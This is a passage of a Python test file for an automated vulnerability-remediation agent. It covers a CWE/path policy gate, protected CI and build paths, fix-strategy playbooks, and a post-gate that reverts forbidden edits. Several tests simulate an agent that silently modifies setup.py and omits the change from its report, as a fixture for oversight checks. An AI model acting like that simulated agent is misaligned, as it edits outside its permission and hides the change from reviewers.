# Copyright 2026 Visa, Inc.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Tests for the Remediation Agent policy gate + playbook + diff post-gate.

The gate is pure deterministic code (no model spend). The post-gate runs the
real diff/revert helpers against tmp git and non-git repos. All token-spending
paths are exercised via monkeypatched seams in test_remediation_agent_remediate.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from vvaharness import config as config_mod
from vvaharness.models import Disposition, FindingCase, RemediationKind
from vvaharness.orchestrator import _default_config
from vvaharness.remediation_agent import frameworks, plugin_runner
from vvaharness.remediation_agent import policy as _policy
from vvaharness.remediation_agent.artifacts.diff import (
    capture_git_diff,
    changed_files_whole_tree,
    changed_since_snapshot,
    snapshot_files,
    snapshot_tree,
    synth_unified_diff,
)
from vvaharness.remediation_agent.artifacts.diff import gitcapture
from vvaharness.remediation_agent.artifacts.diff import snapshot as snapshot_mod
from vvaharness.remediation_agent.models import Gates, RemediationVerdict
from vvaharness.remediation_agent.playbook import Playbook
from vvaharness.remediation_agent.plugin_runner import run as run_mod
from vvaharness.remediation_agent.policy_gate import (
    Action,
    RemediationGate,
    cap_verdict,
    inspect_diff,
)
from vvaharness.remediation_agent.report_parser import parse_findings
from vvaharness.util.events import Event

# The shipped policy allows all CWEs but protects repository-control and CI paths.
# These tests use the fully populated example when they need CWE allow/deny rules.
EXAMPLE_POLICY = str(
    Path(__file__).resolve().parent.parent / "inputs" / "remediation_policy.yaml.example")


def _reverted_paths(out_dir: Path) -> tuple[str, ...]:
    """The paths the harness rolled back, as recorded on the persisted attempt."""
    case = FindingCase.read(out_dir / "finding_case.json")
    return case.attempts[-1].reverted_paths


@pytest.fixture
def gate():
    return RemediationGate(EXAMPLE_POLICY)  # fully-populated deny/allow/path lists


def test_deny_root_cwe_is_guidance(gate):
    d = gate.decide("CWE-284", "app/x.py")
    assert d.action is Action.GUIDANCE_ONLY
    assert not d.may_generate_patch
    assert d.matched_rule == "deny:CWE-284"


def test_deny_descendant_cwe_is_guidance(gate):
    # CWE-862 is a descendant of CWE-284 in the policy file.
    d = gate.decide("CWE-862", "app/x.py")
    assert d.action is Action.GUIDANCE_ONLY
    assert "descendant_of:CWE-284" in d.reason


def test_allow_cwe_is_patch(gate):
    d = gate.decide("CWE-89", "app/db.py")
    assert d.action is Action.PATCH
    assert d.may_generate_patch


def test_allow_cwe_xss_is_patch(gate):
    d = gate.decide("CWE-79", "app/views.py")
    assert d.action is Action.PATCH


def test_deny_paths_block_allowed_cwe(gate):
    # CWE-89 is allowed, but an auth/ path is a sensitive subsystem.
    d = gate.decide("CWE-89", "src/auth/login.py")
    assert d.action is Action.GUIDANCE_ONLY
    assert d.reason.startswith("sensitive_path:")


def test_default_action_is_deny_for_unlisted_cwe(gate):
    d = gate.decide("CWE-99", "app/x.py")
    assert d.action is Action.GUIDANCE_ONLY
    assert d.reason == "default_action"


def test_a_denied_tag_cwe_makes_an_allowed_finding_guidance_only(gate):
    """The fix prompt names every tag as Also CWE, so a tag the policy denies blocks the patch."""
    d = gate.decide_finding("CWE-89", ["CWE-862"], "app/db.py")
    assert d.action is Action.GUIDANCE_ONLY
    assert d.reason.startswith("also_cwe:CWE-862:")
    assert d.matched_rule == "deny:CWE-862"
    # an allowed tag, or the main CWE repeated as a tag, leaves the main decision alone
    assert gate.decide_finding("CWE-89", ["CWE-79", "CWE-89"], "app/db.py") == gate.decide(
        "CWE-89", "app/db.py")


def test_pre_decision_reads_the_tag_cwes(gate):
    ctx = _policy.PolicyContext(gate=gate, playbook=Playbook(), frameworks=set(), enabled=True)
    finding = parse_findings(_REPORT)[0]
    finding.finding.tags = ["CWE-862"]
    pre = _policy.pre_decision(ctx, finding)
    assert not pre.allowed
    assert pre.cwe == "CWE-89"
    assert pre.decision.reason.startswith("also_cwe:CWE-862:")


def test_unmapped_cwe_is_guidance(gate):
    assert gate.decide(None, "app/x.py").action is Action.GUIDANCE_ONLY
    assert gate.decide("not-a-cwe", "app/x.py").action is Action.GUIDANCE_ONLY


def test_kill_switch_env(gate, monkeypatch):
    monkeypatch.setenv("VVAHARNESS_REMEDIATE_DISABLE", "1")
    d = gate.decide("CWE-89", "app/db.py")          # normally auto
    assert d.action is Action.GUIDANCE_ONLY
    assert d.reason == "kill_switch_env"


def test_kill_switch_file(tmp_path, monkeypatch):
    sentinel = tmp_path / ".off"
    sentinel.write_text("x")
    # Hand-write a tiny policy that points the kill-switch file at the sentinel.
    pol = tmp_path / "policy.yaml"
    pol.write_text(
        "schema_version: '1.0'\n"
        "default_action: deny\n"
        f"kill_switch: {{file: {sentinel}}}\n"
        "allow:\n  - {id: CWE-89}\n",
        encoding="utf-8")
    g = RemediationGate(pol)
    assert g.decide("CWE-89", "app/db.py").action is Action.GUIDANCE_ONLY


def test_fail_closed_on_bad_policy(tmp_path):
    bad = tmp_path / "missing.yaml"   # does not exist → load fails
    g = RemediationGate(bad)
    assert g.decide("CWE-89", "app/db.py").action is Action.GUIDANCE_ONLY


def test_policy_enforcement_defaults_on_when_key_is_omitted():
    class Config:
        step_remediate = object()

    assert _policy.policy_enabled(Config()) is True


def test_patch_touches_forbidden_root_setup_py(gate):
    assert gate.patch_touches_forbidden(["setup.py"]) == "**/setup.py"
    assert gate.patch_touches_forbidden(["pkg/Makefile"]) == "**/Makefile"
    assert gate.patch_touches_forbidden(["scripts/deploy.sh"]) == "**/*.sh"


def test_patch_touches_forbidden_clean(gate):
    assert gate.patch_touches_forbidden(["app/db.py", "app/views.py"]) is None


def test_shipped_policy_forbids_repository_control_paths():
    gate = RemediationGate()
    protected = [
        ".git/hooks/pre-commit",
        ".github/workflows/ci.yml",
        ".gitlab-ci.yml",
        ".circleci/config.yml",
        ".buildkite/pipeline.yml",
        "Jenkinsfile",
        "azure-pipelines.yml",
        "bitbucket-pipelines.yml",
        "cloudbuild.yaml",
        "buildspec.yml",
        ".githooks/pre-commit",
        ".husky/pre-commit",
    ]
    assert gate.forbidden_files(protected) == protected
    assert gate.patch_touches_forbidden(["src/app.py"]) is None


def test_shipped_policy_denies_a_finding_in_a_forbidden_path_before_any_session():
    gate = RemediationGate()
    decision = gate.decide("CWE-94", ".github/workflows/ci.yml")
    assert decision.action is Action.GUIDANCE_ONLY
    assert decision.reason == "forbidden_path:**/.github/**"
    assert decision.matched_rule == "forbid_patch_path:**/.github/**"
    assert gate.decide("CWE-94", "src\\.github\\x.yml").action is Action.GUIDANCE_ONLY
    assert gate.decide("CWE-94", "app/ci.py").action is Action.PATCH


def test_deny_paths_still_win_over_forbid_patch_paths(tmp_path):
    pol = tmp_path / "p.yaml"
    pol.write_text(
        'schema_version: "1.0"\ndefault_action: allow\n'
        'deny_paths: ["**/.github/**"]\nforbid_patch_paths: ["**/.github/**"]\n',
        encoding="utf-8")
    decision = RemediationGate(pol).decide("CWE-94", ".github/workflows/ci.yml")
    assert decision.reason == "sensitive_path:**/.github/**"


def test_shipped_default_policy_is_permissive_by_design():
    """Pins the product's chosen default. The bundled policy ships
    ``default_action: allow`` with empty ``deny``/``deny_paths`` — every CWE
    and path is patch-eligible except ``forbid_patch_paths``. This is an
    intentional, not accidental, default; a change to it must update this
    test deliberately, not slip through unnoticed."""
    gate = RemediationGate()
    assert gate.is_permissive_default is True
    assert gate.decide("CWE-20", "app/x.py").action is Action.PATCH
    assert gate.forbid_patch_paths   # still protects CI/VCS/build files


def test_example_policy_is_not_permissive_default(gate):
    """Contrast fixture: the fully-populated example (default_action: deny,
    non-empty deny/allow) is NOT flagged permissive."""
    assert gate.is_permissive_default is False


def test_forbidden_files_union(gate):
    bad = gate.forbidden_files(["app/db.py", "setup.py", "src/auth/x.py"])
    assert "setup.py" in bad and "src/auth/x.py" in bad
    assert "app/db.py" not in bad


def test_cap_verdict():
    assert cap_verdict(Action.PATCH, True) == "ACCEPT"
    assert cap_verdict(Action.PATCH, False) == "REJECT"
    assert cap_verdict(Action.GUIDANCE_ONLY, True) == "REJECT"


def test_inspect_diff_git_headers():
    diff = ("diff --git a/app/db.py b/app/db.py\n"
            "--- a/app/db.py\n+++ b/app/db.py\n@@ -1 +1 @@\n-x\n+y\n")
    assert inspect_diff(diff) == ["app/db.py"]


def test_inspect_diff_synth_and_new_file():
    diff = ("# (synthesized diff — target is not a git repository)\n"
            "diff --git a/new.py b/new.py\n--- /dev/null\n+++ b/new.py\n+print(1)\n")
    assert inspect_diff(diff) == ["new.py"]


def test_inspect_diff_empty():
    assert inspect_diff(None) == []
    assert inspect_diff("") == []


@pytest.fixture
def pb():
    return Playbook()


def test_playbook_resolves_python_default(pb):
    s = pb.resolve("CWE-89", "python", set())
    assert s is not None and s.name == "parameterized-query"
    assert s.confidence == "auto"
    assert "parameter" in s.instruction.lower()


def test_playbook_framework_beats_default(pb):
    s = pb.resolve("CWE-89", "python", {"django"})
    assert s.name == "orm-or-params"


def test_playbook_falls_back_to_cwe_fallback(pb):
    # An unknown language for CWE-89 → CWE-level fallback strategy.
    s = pb.resolve("CWE-89", "haskell", set())
    assert s is not None and s.name == "input-allowlist"


def test_playbook_unknown_cwe_returns_none(pb):
    assert pb.resolve("CWE-99999", "python", set()) is None


def test_strategy_prompt_block_is_authoritative(pb):
    block = pb.resolve("CWE-89", "python", set()).as_prompt_block()
    assert "Required fix strategy: parameterized-query" in block
    assert "do not invent an alternative approach" in block


def test_language_for():
    assert frameworks.language_for("a/b/c.py") == "python"
    assert frameworks.language_for("x.ts") == "javascript"
    assert frameworks.language_for("x.unknownext") == "default"


def _verdict(changes, *, gates=None):
    # Default to all-passing gates so the clean-path audit label is ACCEPT
    # (the post-gate derives ACCEPT/REJECT from verdict.gates; pass a failing
    # Gates() to exercise the REJECT path).
    g = gates if gates is not None else Gates(
        source="pass", sink="pass", missing_control="pass")
    return RemediationVerdict(
        finding_index=1, verdict="Fixed", gates=g,
        changes=[{"file": f, "summary": "x"} for f in changes], summary="ok")


def _git_init(repo, autocrlf="false"):
    # The eol settings are set in the repo so the machine's git config (Git for Windows sets
    # core.autocrlf=true system-wide) cannot change the bytes a restore from the index writes.
    subprocess.run(["git", "-C", str(repo), "init", "-q"], check=True)
    for key, value in (("core.autocrlf", autocrlf), ("core.eol", "lf")):
        subprocess.run(["git", "-C", str(repo), "config", key, value], check=True)
    subprocess.run(["git", "-C", str(repo), "add", "-A"], check=True,
                   capture_output=True)
    subprocess.run(["git", "-C", str(repo), "-c", "user.email=t@t",
                    "-c", "user.name=t", "commit", "-qm", "init"],
                   check=True, capture_output=True)


_REPORT = """# Agentic SAST — app

## Findings (1)

### 1. [HIGH] SQLi in db helper
**Class:** CWE-89
**File:** `app/db.py:10-10`

#### Description
interpolated SQL
"""


def _ctx(repo):
    ctx = _policy.PolicyContext(
        gate=RemediationGate(EXAMPLE_POLICY), playbook=Playbook(),
        frameworks=set(), enabled=True)
    return ctx


def test_post_gate_reverts_forbidden_file_only(tmp_path):
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "setup.py").write_text("VERSION = '1.0'\n", encoding="utf-8")
    _git_init(repo)

    before = {"app/db.py": "sql = f'... {x}'\n", "setup.py": "VERSION = '1.0'\n"}
    # the "agent" edits BOTH an allowed file and a forbidden one
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    (repo / "setup.py").write_text("VERSION = '9.9'  # tampered\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    assert pre.allowed  # CWE-89 in app/db.py is allowed

    verdict = _verdict(["app/db.py", "setup.py"])
    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)

    # forbidden file reverted on disk; allowed edit kept
    assert "setup.py" in post.reverted
    assert (repo / "setup.py").read_text() == "VERSION = '1.0'\n"
    assert "# fixed" in (repo / "app" / "db.py").read_text()
    # forbidden change dropped from the verdict; verdict downgraded
    assert [c.file for c in verdict.changes] == ["app/db.py"]
    assert verdict.verdict == "Needs Review"
    assert post.final_verdict == "REJECT"
    assert post.matched_globs  # records the matched glob


def test_post_gate_noop_when_all_allowed(tmp_path):
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)
    before = {"app/db.py": "sql = f'... {x}'\n"}
    (repo / "app" / "db.py").write_text("sql = '...'\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    verdict = _verdict(["app/db.py"])
    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)
    assert post.reverted == []
    assert not post.downgraded
    assert post.final_verdict == "ACCEPT"   # patch allowed + gates passed
    assert [c.file for c in verdict.changes] == ["app/db.py"]


def test_post_gate_clean_path_rejects_when_gates_not_passed(tmp_path):
    """On the clean (nothing-reverted) path the audit label is derived from
    the agent's OWN verdict.gates — a 'fail'/'partial' gate yields REJECT, not a
    rubber-stamped ACCEPT."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)
    before = {"app/db.py": "sql = f'... {x}'\n"}
    (repo / "app" / "db.py").write_text("sql = '...'\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    # gates not all 'pass' → clean path must REJECT even with no reverts.
    verdict = _verdict(["app/db.py"],
                       gates=Gates(source="pass", sink="fail", missing_control="pass"))
    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)
    assert post.reverted == []
    assert not post.downgraded
    assert post.final_verdict == "REJECT"   # derived from failing gate


def test_post_gate_rejects_not_fixed_attempt_without_diff(tmp_path):
    """Policy permission cannot turn an unapplied fix into ACCEPT."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    verdict = RemediationVerdict(
        finding_index=1, verdict="Not Fixed",
        gates=Gates(source="pass", sink="pass", missing_control="pass"),
        changes=[], summary="No safe patch could be applied.")

    post = _policy.enforce_post(
        ctx, finding, verdict, pre, repo=repo,
        before_snapshot={"app/db.py": "sql = f'... {x}'\n"})

    assert post.reverted == []
    assert post.final_verdict == "REJECT"


def test_persisted_verdict_rejects_no_diff_despite_prior_worktree_changes(
        tmp_path, monkeypatch):
    """An earlier finding's dirty patch cannot make this no-op look accepted."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    path = repo / "app" / "db.py"
    path.write_text("sql = unsafe\n", encoding="utf-8")
    _git_init(repo)
    # Simulate an edit left in the worktree by an earlier finding.  The current
    # attempt snapshots this state and makes no further change.
    path.write_text("sql = parameterized\n", encoding="utf-8")

    verdict = RemediationVerdict(
        finding_index=1, verdict="Not Fixed",
        gates=Gates(source="pass", sink="pass", missing_control="pass"),
        changes=[], summary="Could not apply this finding's fix.")
    monkeypatch.setattr(plugin_runner, "_invoke", lambda *a, **k: verdict)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"

    out = tmp_path / "out"
    remediation = plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], out, cfg=cfg, repo=repo, mode="fix",
        policy_ctx=_ctx(repo))
    triage = json.loads((out / "evidence" / "triage.json").read_text())

    assert remediation.kind is RemediationKind.NO_ACTION
    assert remediation.diff == ""
    assert triage["diff_captured"] is False
    assert triage["final_verdict"] == "REJECT"
    assert triage["policy_reason"] == "no_diff_captured"
    assert triage["policy_pre_reason"] == "allow_list"


def test_apply_plugin_reverts_in_flight_edit_on_engine_timeout(tmp_path, monkeypatch):
    """A timeout (or any engine exception) mid-session must not: (1) propagate out of
    apply_plugin and abort the whole batch, (2) leave a half-applied edit on disk with
    no trace, or (3) skip writing a case file. Reproduces exactly: before this fix,
    apply_plugin had no try/except around the engine call at all, so a raise there
    skipped harness_amend/write_case entirely and the in-flight edit from the
    interrupted session was never reverted."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    path = repo / "app" / "db.py"
    original = "sql = f'... {x}'\n"
    path.write_text(original, encoding="utf-8")
    _git_init(repo)

    def _crashing_invoke(*a, **k):
        # Simulate a session that got partway through an edit before the timeout fired.
        path.write_text("sql = 'PARTIALLY-WRITTEN", encoding="utf-8")
        raise TimeoutError("session exceeded wall clock")

    monkeypatch.setattr(plugin_runner, "_invoke", _crashing_invoke)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"

    out = tmp_path / "out"
    remediation = plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], out, cfg=cfg, repo=repo, mode="fix")

    assert path.read_text() == original, "the in-flight edit must be reverted"
    assert remediation.kind is RemediationKind.NO_ACTION
    assert "session failed" in remediation.summary
    case = json.loads((out / "finding_case.json").read_text())
    assert case["state"] == "declined"


def test_apply_plugin_timeout_revert_spares_pre_existing_dirty_files(tmp_path, monkeypatch):
    """The revert-on-failure baseline is taken PER ATTEMPT, so a file the user already
    had modified/untracked before this attempt started is never touched — only paths
    that changed DURING this specific (failed) engine call are rolled back."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)
    # The user's own untracked WIP file, already dirty BEFORE this attempt starts.
    users_file = repo / "NOTES.txt"
    users_file.write_text("my own notes\n", encoding="utf-8")

    def _crashing_invoke(*a, **k):
        (repo / "app" / "db.py").write_text("sql = 'PARTIAL", encoding="utf-8")
        raise TimeoutError("session exceeded wall clock")

    monkeypatch.setattr(plugin_runner, "_invoke", _crashing_invoke)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"

    plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], tmp_path / "out", cfg=cfg, repo=repo, mode="fix")

    assert (repo / "app" / "db.py").read_text() == "sql = f'... {x}'\n"
    assert users_file.read_text() == "my own notes\n"


def test_apply_plugin_timeout_revert_preserves_earlier_cases_own_edit(
        tmp_path, monkeypatch):
    """Nothing is committed between S10 cases in one run, so a file an EARLIER case
    already fixed (still uncommitted) is dirty before a LATER, failing case's call even
    starts. If that later case's crash further modifies the SAME file, reverting it must
    restore the earlier case's accepted content -- never HEAD, which would destroy that
    earlier, legitimate fix, not just this failing attempt's own in-flight edit."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    path = repo / "app" / "db.py"
    path.write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"

    # Case A (an earlier finding, same file): a real fix, left UNCOMMITTED on purpose --
    # nothing is committed between cases in one S10 run.
    earlier_fix = "sql = '...'  # fixed by an earlier case\n"
    monkeypatch.setattr(plugin_runner, "_invoke", lambda *a, **k: (
        path.write_text(earlier_fix, encoding="utf-8"),
        RemediationVerdict(
            finding_index=1, verdict="Fixed",
            gates=Gates(source="pass", sink="pass", missing_control="pass"),
            changes=[{"file": "app/db.py", "summary": "x"}], summary="ok"))[1])
    plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], tmp_path / "out_a", cfg=cfg, repo=repo, mode="fix")
    assert path.read_text() == earlier_fix

    # Case B (a different finding, SAME file): crashes after modifying db.py further.
    def _crashing_invoke(*a, **k):
        path.write_text("sql = 'CASE-B-PARTIAL-GARBAGE", encoding="utf-8")
        raise TimeoutError("session exceeded wall clock")

    monkeypatch.setattr(plugin_runner, "_invoke", _crashing_invoke)
    plugin_runner.apply_plugin(
        parse_findings(_REPORT)[0], tmp_path / "out_b", cfg=cfg, repo=repo, mode="fix")

    # Case A's fix survives; case B's in-flight garbage is gone. Reverting to HEAD here
    # (the pre-fix content) would be the bug this test guards against.
    assert path.read_text() == earlier_fix


def test_post_gate_reverts_forbidden_file_omitted_from_changes(tmp_path):
    """A forbidden edit the agent made but OMITTED from verdict.changes
    must still be discovered (via the whole-tree git observation) and reverted.

    The agent reports only the allowed file; it silently also tampered with
    setup.py. The post-gate must catch and roll back setup.py regardless."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "setup.py").write_text("VERSION = '1.0'\n", encoding="utf-8")
    _git_init(repo)

    # Snapshot only the finding's own file (this is what the runner snapshots
    # up-front from finding.file) — setup.py was NOT snapshotted, exactly as it
    # would not be when the agent edits it off-book.
    before = {"app/db.py": "sql = f'... {x}'\n"}
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    (repo / "setup.py").write_text("VERSION = '9.9'  # tampered\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    assert pre.allowed

    # The agent's self-reported changes OMIT setup.py.
    verdict = _verdict(["app/db.py"])
    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)

    # whole-tree observation caught the omitted forbidden edit and reverted it.
    assert "setup.py" in post.reverted
    assert (repo / "setup.py").read_text() == "VERSION = '1.0'\n"
    # the allowed edit is preserved
    assert "# fixed" in (repo / "app" / "db.py").read_text()
    assert post.final_verdict == "REJECT"
    assert post.matched_globs


def test_post_gate_does_not_revert_preexisting_untracked_forbidden_file(tmp_path):
    """A forbidden-path file that was ALREADY untracked before remediation started
    (e.g. the user's own WIP CI change) must not be mistaken for an agent edit.

    The real runner snapshots any pre-existing forbidden-glob match up front
    (``_snapshot_targets`` -> ``worktree_forbidden_matches``), so ``before_snapshot``
    carries its original content. The agent here edits only app/db.py and never
    touches setup.py — the post-gate must leave setup.py alone and accept the fix."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)

    # Untracked, pre-existing WIP file matching a forbidden path — added AFTER the
    # commit, so it's untracked when remediation starts, same as a real WIP CI change.
    (repo / "setup.py").write_text("VERSION = '1.0'  # user's own untracked WIP\n",
                                   encoding="utf-8")

    # The runner's up-front snapshot already walks the tree for forbidden-glob
    # matches, so it captures setup.py's pre-existing content here too.
    before = {
        "app/db.py": "sql = f'... {x}'\n",
        "setup.py": "VERSION = '1.0'  # user's own untracked WIP\n",
    }
    # The agent edits ONLY app/db.py; setup.py is left untouched.
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    assert pre.allowed

    verdict = _verdict(["app/db.py"])
    post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo,
                                before_snapshot=before)

    assert post.reverted == []
    assert not post.downgraded
    assert post.final_verdict == "ACCEPT"
    assert verdict.verdict == "Fixed"
    assert (repo / "setup.py").read_text() == "VERSION = '1.0'  # user's own untracked WIP\n"


def test_whole_tree_lists_untracked_without_polluting_index(tmp_path):
    """changed_files_whole_tree must surface agent-created untracked files
    (the post-gate's whole-tree ground truth) WITHOUT intent-adding anything
    into the target's git index. The previous ``git add -N -- .`` intent-added
    every untracked path — harness artifacts, unrelated user files — once per
    finding."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("x = 1\n", encoding="utf-8")
    _git_init(repo)

    # Agent creates new untracked files: a real fix plus unrelated harness output.
    (repo / "app" / "new_helper.py").write_text("y = 2\n", encoding="utf-8")
    (repo / "security-scan").mkdir()
    (repo / "security-scan" / "report.json").write_text("{}\n", encoding="utf-8")

    changed = changed_files_whole_tree(repo)

    # Ground truth preserved: untracked files surface at file granularity.
    assert "app/new_helper.py" in changed
    assert "security-scan/report.json" in changed

    # Core guard: the index was NOT mutated. An intent-add (`git add -N`)
    # would make these paths appear in `git ls-files`; an untracked file does
    # not. This assertion FAILS on the old whole-tree `add -N -- .` and passes
    # once the intent-add is removed.
    tracked = subprocess.run(
        ["git", "-C", str(repo), "ls-files"],
        capture_output=True, text=True).stdout.splitlines()
    assert "app/new_helper.py" not in tracked, "untracked file was intent-added"
    assert "security-scan/report.json" not in tracked, "harness artifact intent-added"
    assert tracked == ["app/db.py"], f"index polluted: {tracked!r}"


def test_whole_tree_scopes_to_repo_when_nested_in_a_larger_git_repo(tmp_path):
    """A target repo copied in (not cloned) has no .git of its own. `git -C
    <target> status` then silently discovers the ENCLOSING repo's .git and
    reports changes across its ENTIRE tree, toplevel-relative — so an
    unrelated untracked file far outside the target (e.g. this harness's own
    checkout) was misread as something the remediation agent touched, and
    the policy post-gate reverted/declined real fixes because of it."""
    outer = tmp_path / "outer"
    (outer / "unrelated").mkdir(parents=True)
    (outer / "unrelated" / "Jenkinsfile").write_text("pipeline {}\n", encoding="utf-8")
    repo = outer / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("x = 1\n", encoding="utf-8")
    _git_init(outer)

    # The agent's real edit lands inside repo's own subtree.
    (repo / "app" / "new_helper.py").write_text("y = 2\n", encoding="utf-8")

    changed = changed_files_whole_tree(repo)

    assert "app/new_helper.py" in changed
    assert not any("Jenkinsfile" in f or "unrelated" in f for f in changed), (
        f"leaked a file outside repo's own subtree: {changed!r}")


def test_enforce_post_does_not_leave_intent_to_add_entries(tmp_path):
    """``enforce_post`` -> ``capture_git_diff`` runs ``git add -N`` on the
    whole-tree path list (harness output + any pre-existing untracked user
    file) to make new files show up in the diff, but must never leave those
    intent-to-add entries behind. An entry left behind is invisible to
    ``git diff --cached`` yet becomes a real commit on ``git commit -a`` /
    ``git add -u``. Run two cases back to back (as a multi-finding
    remediation run would) to confirm the leak doesn't accumulate case over
    case."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(repo)

    # Pre-existing untracked user file (e.g. WIP notes), never meant to be committed.
    (repo / "NOTES.txt").write_text("wip notes\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]

    for case in range(2):
        pre = _policy.pre_decision(ctx, finding)
        assert pre.allowed

        # Each case also leaves its own harness artefact behind, like
        # security-remediation/<case>/ in the real runner.
        case_dir = repo / "security-remediation" / f"{case:02d}_case"
        case_dir.mkdir(parents=True)
        (case_dir / "evidence.json").write_text("{}\n", encoding="utf-8")

        verdict = _verdict(["app/db.py"])
        post = _policy.enforce_post(ctx, finding, verdict, pre, repo=repo)
        # With no baseline the user's own untracked file is kept: flagged for review, never reverted
        assert post.reverted == []
        assert (repo / "NOTES.txt").read_text(encoding="utf-8") == "wip notes\n"

    tracked = subprocess.run(
        ["git", "-C", str(repo), "ls-files"],
        capture_output=True, text=True).stdout.splitlines()
    status = subprocess.run(
        ["git", "-C", str(repo), "status", "--porcelain"],
        capture_output=True, text=True).stdout

    # Core guard: no intent-to-add ("A ") entries for anything the "agent"
    # never reported as a change. Only app/db.py may show as a real
    # modification; everything else stays untracked.
    assert tracked == ["app/db.py"], f"index polluted: {tracked!r}"
    assert "NOTES.txt" not in tracked
    assert not any(line.startswith("A ") for line in status.splitlines()), (
        f"intent-to-add entries leaked into the index:\n{status}")


def test_whole_tree_parses_rename_old_path_with_space_3rd_char(tmp_path):
    """A porcelain ``-z`` rename record carries the ORIGINAL path as a bare
    NUL token with no ``XY `` prefix. The parser must consume it verbatim — an
    original path whose 3rd char is a space (e.g. ``ab cde/x.py``) must NOT be
    mangled to ``cde/x.py``, which would slip past the forbid/deny glob and let
    the renamed-away forbidden path escape revert."""
    repo = tmp_path / "repo"
    # Directory name "ab cde" puts a space at index 2 of the old path.
    (repo / "ab cde").mkdir(parents=True)
    (repo / "ab cde" / "x.py").write_text("content\n", encoding="utf-8")
    _git_init(repo)

    # Staged rename → status emits `R  <new>\0<old>` with old as a bare token.
    subprocess.run(["git", "-C", str(repo), "mv", "ab cde/x.py", "ab cde/y.py"],
                   check=True, capture_output=True)

    changed = changed_files_whole_tree(repo)

    # Both the new path and the EXACT original path surface...
    assert "ab cde/y.py" in changed
    assert "ab cde/x.py" in changed
    # ...and the mangled (prefix-stripped) form must NOT appear.
    assert "cde/x.py" not in changed


def test_worktree_forbidden_matches_scans_non_git_tree(tmp_path):
    """Unit: the non-git fallback scan finds working-tree files matching the
    gate's forbidden/sensitive globs (so the runner can snapshot them up-front
    and the post-gate can revert an agent-omitted edit)."""
    repo = tmp_path / "plain"
